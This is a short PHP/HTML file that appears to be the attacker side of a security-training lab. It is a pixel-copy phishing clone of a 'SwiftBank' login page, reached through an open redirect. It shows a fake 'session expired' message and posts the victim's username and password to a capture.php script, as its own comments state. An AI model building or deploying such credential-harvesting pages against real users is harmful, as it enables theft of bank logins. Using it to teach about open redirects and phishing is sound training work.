<?php
/* ============================================================
   ATTACKER SITE - Fake SwiftBank login (phishing clone)
   --------------------------------------------------------
   This page is a pixel-for-pixel copy of SwiftBank's login.
   The victim lands here AFTER the client-side open redirect on
   the REAL SwiftBank site bounced their browser to us.

   We tell them their "session expired" so they re-enter their
   credentials, which we POST to capture.php to steal them.

   FOR SECURITY TRAINING ONLY.
   ============================================================ */
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Log in &middot; SwiftBank</title>
    <link rel="stylesheet" href="assets/style.css">
</head>
<body>
    <!-- Cloned SwiftBank header: looks identical to the real site -->
    <div class="topbar">
        <div class="brand"><span>&#127974;</span> SwiftBank</div>
        <nav><a href="#">Home</a></nav>
    </div>

    <div class="wrap center">
        <div class="card">
            <h1>Session expired</h1>
            <p class="muted">For your security, please log in again to continue.</p>

            <div class="alert">Your session timed out due to inactivity.</div>

            <!-- Credentials are posted to the ATTACKER's capture script -->
            <form method="POST" action="capture.php">
                <label for="username">Username</label>
                <input type="text" id="username" name="username" autofocus required>

                <label for="password">Password</label>
                <input type="password" id="password" name="password" required>

                <button class="btn" type="submit">Log in</button>
            </form>
        </div>
        <p class="muted" style="text-align:center;">&copy; SwiftBank. All rights reserved.</p>
    </div>
</body>
</html>
